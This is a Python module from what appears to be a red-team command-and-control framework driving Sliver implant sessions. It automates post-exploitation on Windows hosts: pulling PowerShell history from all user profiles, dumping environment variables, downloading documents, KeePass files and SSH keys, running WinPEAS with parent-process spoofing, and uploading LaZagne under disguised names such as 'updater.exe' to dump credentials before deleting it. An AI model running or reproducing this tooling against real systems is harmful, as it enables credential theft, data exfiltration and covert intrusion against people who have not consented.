"""
Discovery operations: PS history, environment variables, user file collection,
root directory listing, WinPEAS enumeration.

Each public function is a standalone entry point callable from action_runner
via python_module command type: collection.collect_ps_history, etc.
"""

import os
import random
from pathlib import Path

from .base import (
    BaseOperation, save_loot_file, extract_download_data,
    execute_assembly_inprocess, execute_assembly_sacrificial,
    upload_overwrite, execute_long,
    parse_process_params, parse_execute_params, resolve_ppid,
    parse_shellcode_params, resolve_shellcode_pid,
    generate_peas_report,
    fmt_assembly, fmt_execute, fmt_shellcode,
)
from .armory import get_script_path
from ..core.database import get_db, execute_write

COLLECT_EXTENSIONS = {
    ".txt", ".pdf", ".xls", ".xlsx", ".doc", ".docx",
    ".kdbx", ".ps1", ".zip",
}

SKIP_FILENAMES = {"desktop.ini"}


async def collect_ps_history(op_id: str, session_id: str, params: dict):
    """Download PowerShell ConsoleHost_history.txt from all accessible user profiles.

    Enumerates C:\\Users to find all user directories, then attempts to download
    the PS history file from each. This collects history from other users when
    running with local admin privileges.
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    # Enumerate user directories under C:\Users
    skip_dirs = {".", "..", "Public", "Default", "Default User", "All Users"}
    user_dirs = []
    try:
        op.log_cmd("ls", "C:\\Users")
        ls_result = await session.ls("C:\\Users")
        if ls_result and ls_result.Files:
            for entry in ls_result.Files:
                if entry.IsDir and entry.Name not in skip_dirs:
                    user_dirs.append(entry.Name)
    except Exception as e:
        op.log(f"Could not enumerate C:\\Users: {e}", level="warn")

    # Fallback: if ls failed, use the session username
    if not user_dirs:
        raw_username = session.username or ""
        username = raw_username.split("\\")[-1] if "\\" in raw_username else raw_username
        if username:
            user_dirs = [username]
        else:
            op.log("Could not determine any user directories, skipping PS history", level="warn")
            return

    collected = 0
    for user_dir in user_dirs:
        history_path = (
            f"C:\\Users\\{user_dir}\\AppData\\Roaming\\Microsoft\\"
            f"Windows\\PowerShell\\PSReadLine\\ConsoleHost_history.txt"
        )
        try:
            op.log_cmd("download", history_path)
            dl = await session.download(history_path)
            raw = extract_download_data(dl)
            if raw:
                filename = f"ConsoleHost_history_{user_dir}.txt"
                local = save_loot_file(op.op_id, op.session_id, filename, raw)
                op.store_loot(
                    "ps_history",
                    filename,
                    file_path=local,
                    remote_path=history_path,
                    size_bytes=len(raw),
                )
                collected += 1
                op.log(f"PS history collected for {user_dir} ({len(raw)} bytes)")
                text = raw.decode("utf-8", errors="replace")
                lines = text.rstrip("\n").split("\n")
                if len(lines) > 20:
                    display = "\n".join(lines[-20:])
                    display += f"\n\n[... showing last 20 of {len(lines)} lines — see Results for full output]"
                else:
                    display = text
                op.log_output(display, header=f"download -- {history_path}")
        except Exception:
            # Access denied or file doesn't exist for this user — expected
            continue

    if collected == 0:
        op.log("No PS history files found for any user", level="warn")
    else:
        op.log(f"PS history collection completed ({collected} user(s))")


async def collect_env_vars(op_id: str, session_id: str, params: dict):
    """Collect environment variables via sa-env BOF or GetEnv RPC fallback."""
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    # Try sa-env BOF first
    try:
        from .bof import call_bof, get_bof_path

        bof_path = get_bof_path("sa-env", session.arch)
        if bof_path:

            op.log("[*] call_extension -- sa-env (via coff-loader)")
            bof_data = bof_path.read_bytes()
            result = await call_bof(session, bof_data, entrypoint="go")

            if result.Response and result.Response.Err:
                op.log(f"sa-env BOF error: {result.Response.Err}", level="error")
                return

            output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
            if output.strip():
                local = save_loot_file(op.op_id, op.session_id, "environment_variables.txt", output.encode())
                op.store_loot(
                    "env_vars",
                    "environment_variables.txt",
                    file_path=local,
                    description="Environment variables (sa-env BOF)",
                    size_bytes=len(output),
                )
                op.log(f"Environment variables collected ({len(output)} bytes)")
                display = output[:102400]
                if len(output) > 102400:
                    display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
                op.log_output(display, header="call_extension -- sa-env")
                return
            op.log("sa-env BOF returned no output, falling back to GetEnv RPC", level="warn")
    except FileNotFoundError as e:
        op.log(f"BOF unavailable ({e}), falling back to GetEnv RPC", level="debug")
    except Exception as e:
        op.log(f"sa-env BOF failed ({e}), falling back to GetEnv RPC", level="warn")

    # Fallback: native GetEnv RPC
    try:
        op.log("[*] get_env -- (all)")
        result = await session.get_env("")

        if result.Response and result.Response.Err:
            op.log(f"get_env error: {result.Response.Err}", level="error")
            return

        if not result.Variables:
            op.log("get_env returned no variables", level="warn")
            return

        output = "\n".join(f"{v.Key}={v.Value}" for v in result.Variables)
        local = save_loot_file(op.op_id, op.session_id, "environment_variables.txt", output.encode())
        op.store_loot(
            "env_vars",
            "environment_variables.txt",
            file_path=local,
            description="Environment variables (GetEnv RPC)",
            size_bytes=len(output),
        )
        op.log(f"Environment variables collected ({len(output)} bytes)")
        display = output[:102400]
        if len(output) > 102400:
            display += f"\n\n[... truncated, {len(output):,} bytes total — see Results for full output]"
        op.log_output(display, header="get_env -- (all)")
    except Exception as e:
        op.log(f"get_env failed: {e}", level="error")


async def collect_user_files(op_id: str, session_id: str, params: dict):
    """Recursively find and download interesting files from user directories."""
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    max_size = int(params.get("max_file_size_mb", 10)) * 1024 * 1024
    search_paths = ["C:\\Users"]

    for search_path in search_paths:
        try:
            await _recursive_collect(session, op, search_path, max_size, depth=0, max_depth=5)
        except Exception as e:
            op.log(f"Error scanning {search_path}: {e}", level="warn")

    op.log("User file collection completed")


async def _recursive_collect(session, op, path: str, max_size: int, depth: int, max_depth: int):
    """Recursively list directories and download matching files."""
    if depth > max_depth:
        return

    try:
        if depth == 0:
            op.log_cmd("ls", path)
        ls_result = await session.ls(path)
    except Exception:
        return

    if not ls_result or not ls_result.Files:
        return

    # Inside .ssh directories, collect all files regardless of extension
    in_ssh_dir = path.rstrip("\\").rsplit("\\", 1)[-1].lower() == ".ssh"

    for entry in ls_result.Files:
        if entry.IsDir:
            if entry.Name in (".", "..", "AppData"):
                continue
            child_path = f"{path}\\{entry.Name}"
            await _recursive_collect(session, op, child_path, max_size, depth + 1, max_depth)
        else:
            if entry.Name in SKIP_FILENAMES:
                continue
            ext = os.path.splitext(entry.Name)[1].lower()
            if (in_ssh_dir or ext in COLLECT_EXTENSIONS) and entry.Size <= max_size:
                remote_full = f"{path}\\{entry.Name}"
                try:
                    op.log_cmd("download", remote_full)
                    dl = await session.download(remote_full)
                    raw = extract_download_data(dl)
                    if raw:
                        local = save_loot_file(op.op_id, op.session_id, entry.Name, raw)
                        op.store_loot(
                            "file",
                            remote_full,
                            file_path=local,
                            remote_path=remote_full,
                            size_bytes=len(raw),
                        )
                        op.log(f"Downloaded: {remote_full} ({len(raw)} bytes)")
                except Exception as e:
                    op.log(f"Failed to download {remote_full}: {e}", level="warn")


async def collect_root_listing(op_id: str, session_id: str, params: dict):
    """Collect root directory listing."""
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    try:
        op.log_cmd("ls", "C:\\")
        ls_result = await session.ls("C:\\")
        if ls_result and ls_result.Files:
            listing = "\n".join(
                f"{'[DIR] ' if f.IsDir else '      '}{f.Name}" for f in ls_result.Files
            )
            op.store_loot(
                "enumeration",
                "root_directory.txt",
                content=listing,
                description="C:\\ directory listing",
            )
            op.log("Root directory listing collected")
            op.log_output(listing, header="ls -- C:\\")
    except Exception as e:
        op.log(f"Root listing failed: {e}", level="warn")


# All WinPEAS check names — used when the user leaves arguments empty.
WINPEAS_ALL_CHECKS = [
    "domain", "systeminfo", "eventsinfo", "userinfo", "processinfo",
    "servicesinfo", "applicationsinfo", "networkinfo",
    "activedirectoryinfo", "cloudinfo", "windowscreds",
    "registryinfo", "browserinfo", "filesinfo",
]

# Checks that crash in a sacrificial process (CredEnumerate / Windows Vault)
# and must be run via --in-process in a separate invocation.
_INPROCESS_ONLY_CHECKS = {"windowscreds"}

# WinPEAS header/footer patterns used to deduplicate when combining output
# from the main run and the separate in-process run.
_WINPEAS_HEADER_END = "Creating files/directories list for search..."
_WINPEAS_FOOTER_START = (
    "       /----------------------------------------------"
    "-----------------------------------\\"
)


def _strip_winpeas_header(output: str) -> str:
    """Remove everything up to and including the header end marker."""
    idx = output.find(_WINPEAS_HEADER_END)
    if idx == -1:
        return output
    newline = output.find("\n", idx)
    if newline == -1:
        return ""
    return output[newline + 1:]


def _strip_winpeas_footer(output: str) -> str:
    """Remove the trailing PEASS banner footer."""
    idx = output.rfind(_WINPEAS_FOOTER_START)
    if idx == -1:
        return output
    return output[:idx]


async def run_winpeas(op_id: str, session_id: str, params: dict):
    """Execute WinPEAS via execute-assembly or execute-shellcode.

    The ``windowscreds`` check crashes in a sacrificial process (it calls
    CredEnumerate which kills the spawned notepad.exe), so it is
    automatically split out and run via ``--in-process``.  All other
    checks run together in one normal execute-assembly call (sacrificial
    process).  If both are needed, the outputs are combined into one loot
    entry with duplicate headers/footers stripped.

    Parameters (from action template):
        exec_method: "execute-assembly" or "execute-shellcode"
        arguments: Space-separated WinPEAS arguments (e.g. "windowscreds filesinfo browserinfo quiet").
                   If empty, all checks are run.
        fileanalysis: If truthy, run a separate pass with "fileanalysis searchpf" (30min timeout)
        filepath: Full path to the WinPEAS binary/shellcode on the operator machine
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    exec_method = params.get("exec_method", "execute-assembly")
    raw_arguments = params.get("arguments", "").strip()
    fileanalysis = params.get("fileanalysis", False)
    if isinstance(fileanalysis, str):
        fileanalysis = fileanalysis.lower() not in ("false", "0", "off", "")
    filepath = params.get("filepath", "").strip()

    # Resolve binary path
    if filepath:
        winpeas_path = Path(filepath)
    else:
        winpeas_path = get_script_path("WinPEAS")

    if not winpeas_path.exists():
        op.log(f"WinPEAS not found at {winpeas_path} — set path in Settings > Scripts Directory", level="error")
        return

    agent_data = winpeas_path.read_bytes()
    op.log(f"Loaded WinPEAS ({len(agent_data)} bytes) from {winpeas_path.name}")

    # --- execute-shellcode path: single fire-and-forget ---
    if exec_method == "execute-shellcode":
        sc_cfg = parse_shellcode_params(params)
        shellcode_pid = await resolve_shellcode_pid(session, sc_cfg["shellcode_pid"])
        op.log(f"Shellcode config: target {sc_cfg['shellcode_pid'] or '(self)'} -> PID {shellcode_pid}")
        op.log(f"[*] {fmt_shellcode(winpeas_path.name, shellcode_pid)}")
        try:
            await session.execute_shellcode(data=agent_data, rwx=False, pid=shellcode_pid)
            op.log("WinPEAS launched via execute-shellcode (output not captured)")
        except Exception as e:
            op.log(f"execute-shellcode failed: {e}", level="error")
        return

    if exec_method != "execute-assembly":
        op.log(f"Unknown execution method: {exec_method}", level="error")
        return

    # --- execute-assembly path ---
    # Resolve process spoofing config
    proc_cfg = parse_process_params(params)
    ppid = await resolve_ppid(session, proc_cfg["ppid"])
    proc_args_str = " ".join(proc_cfg["process_args"])
    op.log_spoof(proc_cfg["process"], proc_args_str, proc_cfg["ppid"], ppid)

    # Parse requested checks; if empty, run everything.
    requested = [a for a in raw_arguments.split() if a.lower() != "quiet"]
    if not requested:
        requested = list(WINPEAS_ALL_CHECKS)

    # Split into normal checks and in-process-only checks
    normal_checks = [c for c in requested if c.lower() not in _INPROCESS_ONLY_CHECKS]
    inproc_checks = [c for c in requested if c.lower() in _INPROCESS_ONLY_CHECKS]

    outputs = []

    # 1) Run normal checks together in one execute-assembly call (sacrificial process)
    if normal_checks:
        normal_args = " ".join(normal_checks) + " quiet"
        await _run_winpeas_pass(
            op, session, agent_data, winpeas_path.name, normal_args,
            timeout=600, label="main", outputs=outputs, in_process=False,
            process=proc_cfg["process"], ppid=ppid, process_args=proc_cfg["process_args"],
        )

    # 2) Run in-process-only checks separately via --in-process (windowscreds etc.)
    if inproc_checks:
        inproc_args = " ".join(inproc_checks) + " quiet"
        await _run_winpeas_pass(
            op, session, agent_data, winpeas_path.name, inproc_args,
            timeout=600, label="in-process", outputs=outputs, in_process=True,
            process=proc_cfg["process"], ppid=ppid, process_args=proc_cfg["process_args"],
        )

    # --- Combine outputs into a single loot entry ---
    if outputs:
        combined = _combine_winpeas_outputs(outputs)
        all_checks = " ".join(requested)
        local = save_loot_file(op.op_id, op.session_id, "winpeas_output.txt", combined.encode())
        op.store_loot(
            "enumeration",
            "WinPEAS Results",
            file_path=local,
            description=f"WinPEAS enumeration output ({all_checks})",
            size_bytes=len(combined),
        )
        op.log(f"WinPEAS Results collected ({len(combined)} bytes)")
        display = combined[:102400]
        if len(combined) > 102400:
            display += f"\n\n[... truncated, {len(combined):,} bytes total — see Results for full output]"
        op.log_output(display, header=fmt_assembly("WinPEAS", all_checks, in_process=True))

        # Generate HTML report via ParsingPeas
        db = get_db()
        row = db.execute(
            "SELECT id FROM loot WHERE operation_id=? AND name='WinPEAS Results' ORDER BY id DESC LIMIT 1",
            (op.op_id,),
        ).fetchone()
        if row:
            loot_id = row["id"]
            output_dir = str(Path(local).parent)
            report_path = generate_peas_report(combined, output_dir, loot_id)
            if report_path:
                execute_write("UPDATE loot SET report_path=? WHERE id=?", (report_path, loot_id))
                op.log("ParsingPeas HTML report generated")
    else:
        op.log("WinPEAS produced no output", level="warn")

    # --- Optional file analysis pass (separate, 30min timeout) ---
    if fileanalysis:
        op.log("Starting file analysis pass (30min timeout)...")
        try:
            op.log(f"[*] {fmt_assembly(winpeas_path.name, 'fileanalysis searchpf quiet', in_process=True)}")
            result = await execute_assembly_inprocess(
                session, assembly=agent_data,
                arguments="fileanalysis searchpf quiet",
                timeout=1800,
            )
            fa_output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
            if fa_output:
                fa_output = _strip_winpeas_header(fa_output)
                fa_output = _strip_winpeas_footer(fa_output)
                local = save_loot_file(op.op_id, op.session_id, "winpeas_fileanalysis.txt", fa_output.encode())
                op.store_loot(
                    "enumeration",
                    "WinPEAS File Analysis",
                    file_path=local,
                    description="WinPEAS file analysis output",
                    size_bytes=len(fa_output),
                )
                op.log(f"WinPEAS File Analysis collected ({len(fa_output)} bytes)")
            else:
                op.log("WinPEAS File Analysis produced no output", level="warn")
        except Exception as e:
            op.log(f"WinPEAS File Analysis failed: {e}", level="error")


async def _run_winpeas_pass(
    op, session, agent_data: bytes, binary_name: str,
    arguments: str, timeout: int, label: str, outputs: list,
    in_process: bool = False,
    process: str = "", ppid: int = 0, process_args: list[str] = None,
):
    """Run a single WinPEAS execute-assembly pass.

    Args:
        in_process: If True, use --in-process (runs inside the implant).
                    If False, use a sacrificial process (default Sliver behavior).
        process: Sacrificial process path.
        ppid: Parent PID to spoof.
        process_args: Arguments for the sacrificial process.
    """
    try:
        if in_process:
            op.log(f"[*] {fmt_assembly(binary_name, arguments, in_process=True)}")
            result = await execute_assembly_inprocess(
                session, assembly=agent_data, arguments=arguments, timeout=timeout,
                process=process, ppid=ppid, process_args=process_args,
            )
        else:
            op.log(f"[*] {fmt_assembly(binary_name, arguments, ppid, process, process_args)}")
            result = await execute_assembly_sacrificial(
                session, assembly=agent_data, arguments=arguments, timeout=timeout,
                process=process, ppid=ppid, process_args=process_args,
            )
        output = result.Output.decode("utf-8", errors="replace") if result.Output else ""
        if output:
            outputs.append(output)
            op.log(f"WinPEAS {label} pass collected ({len(output)} bytes)")
        else:
            op.log(f"WinPEAS {label} pass produced no output", level="warn")
    except Exception as e:
        op.log(f"WinPEAS {label} pass failed: {e}", level="error")


def _combine_winpeas_outputs(outputs: list[str]) -> str:
    """Combine multiple WinPEAS outputs into one.

    Keeps the header from the first output and the footer from the last,
    stripping duplicates from intermediate outputs.
    """
    if len(outputs) == 1:
        return outputs[0]

    parts = []
    for i, output in enumerate(outputs):
        if i == 0:
            # First: keep header, strip footer
            parts.append(_strip_winpeas_footer(output))
        elif i == len(outputs) - 1:
            # Last: strip header, keep footer
            parts.append(_strip_winpeas_header(output))
        else:
            # Middle: strip both
            stripped = _strip_winpeas_header(output)
            stripped = _strip_winpeas_footer(stripped)
            parts.append(stripped)

    return "\n".join(parts)


# Innocuous-looking filenames for upload-execute-remove operations
_DISGUISE_NAMES = [
    "nature.exe", "settings.exe", "preferences.exe", "updater.exe",
    "helper.exe", "config.exe", "optimize.exe", "cleanup.exe",
    "support.exe", "migrate.exe", "repair.exe", "health.exe",
]


async def run_lazagne(op_id: str, session_id: str, params: dict):
    """Upload LaZagne to target, execute it, capture output, then remove.

    Parameters (from action template):
        filepath: Path to the LaZagne binary on the operator machine
        arguments: Arguments to pass to LaZagne (default: "all")
    """
    op = BaseOperation(op_id, session_id, target_type=params.get("_target_type", "session"), action_id=params.get("_action_id"))
    session = await op.get_session()

    filepath = params.get("filepath", "").strip()
    arguments = params.get("arguments", "all").strip()

    if not filepath:
        op.log("No LaZagne binary path specified", level="error")
        return

    local_path = Path(filepath)
    if not local_path.exists():
        op.log(f"LaZagne binary not found: {local_path}", level="error")
        return

    binary_data = local_path.read_bytes()
    op.log(f"Loaded LaZagne ({len(binary_data)} bytes) from {local_path.name}")

    # Resolve execute config (ppid only for execute method)
    exec_cfg = parse_execute_params(params)
    ppid = await resolve_ppid(session, exec_cfg["ppid"])

    # Pick a random innocuous filename for the upload
    remote_name = random.choice(_DISGUISE_NAMES)
    remote_dir = "C:\\Windows\\Tasks"
    remote_path = f"{remote_dir}\\{remote_name}"

    # Step 1: Upload (scale timeout for large files — assume ≥10 KB/s)
    upload_timeout = max(300, len(binary_data) // 10000)
    op.log_cmd("upload", local_path.name, dest=remote_path)
    try:
        await upload_overwrite(session, remote_path, binary_data, timeout=upload_timeout)
        op.log(f"Uploaded {local_path.name} as {remote_path}")
    except Exception as e:
        op.log(f"Upload failed: {e}", level="error")
        return

    # Step 2: Execute
    arg_list = arguments.split()
    lazagne_header = fmt_execute(remote_path, arguments, ppid)
    op.log(f"[*] {lazagne_header}")
    try:
        result = await execute_long(
            session, remote_path, arg_list,
            output=True, timeout=120, ppid=ppid,
        )
        stdout = result.Stdout.decode("utf-8", errors="replace") if result.Stdout else ""
        stderr = result.Stderr.decode("utf-8", errors="replace") if result.Stderr else ""

        combined = ""
        if stdout.strip():
            local_file = save_loot_file(op.op_id, op.session_id, "lazagne_output.txt", stdout.encode())
            op.store_loot(
                "credentials",
                "LaZagne Results",
                file_path=local_file,
                description=f"LaZagne credential dump ({arguments})",
                size_bytes=len(stdout),
            )
            combined = stdout[:102400]
            if len(stdout) > 102400:
                combined += f"\n\n[... truncated, {len(stdout):,} bytes total — see Results for full output]"
        else:
            op.log("LaZagne produced no stdout output", level="warn")

        if stderr.strip():
            combined += ("\n" if combined else "") + f"stderr: {stderr.strip()}"
        if combined:
            op.log_output(combined, header=lazagne_header)

    except Exception as e:
        op.log(f"LaZagne execution failed: {e}", level="error")

    # Step 3: Remove binary from target
    try:
        op.log(f"[*] rm -- {remote_path}")
        await session.rm(remote_path)
        op.log(f"Removed {remote_path}")
    except Exception:
        op.log(f"Could not clean up {remote_path}", level="warn")
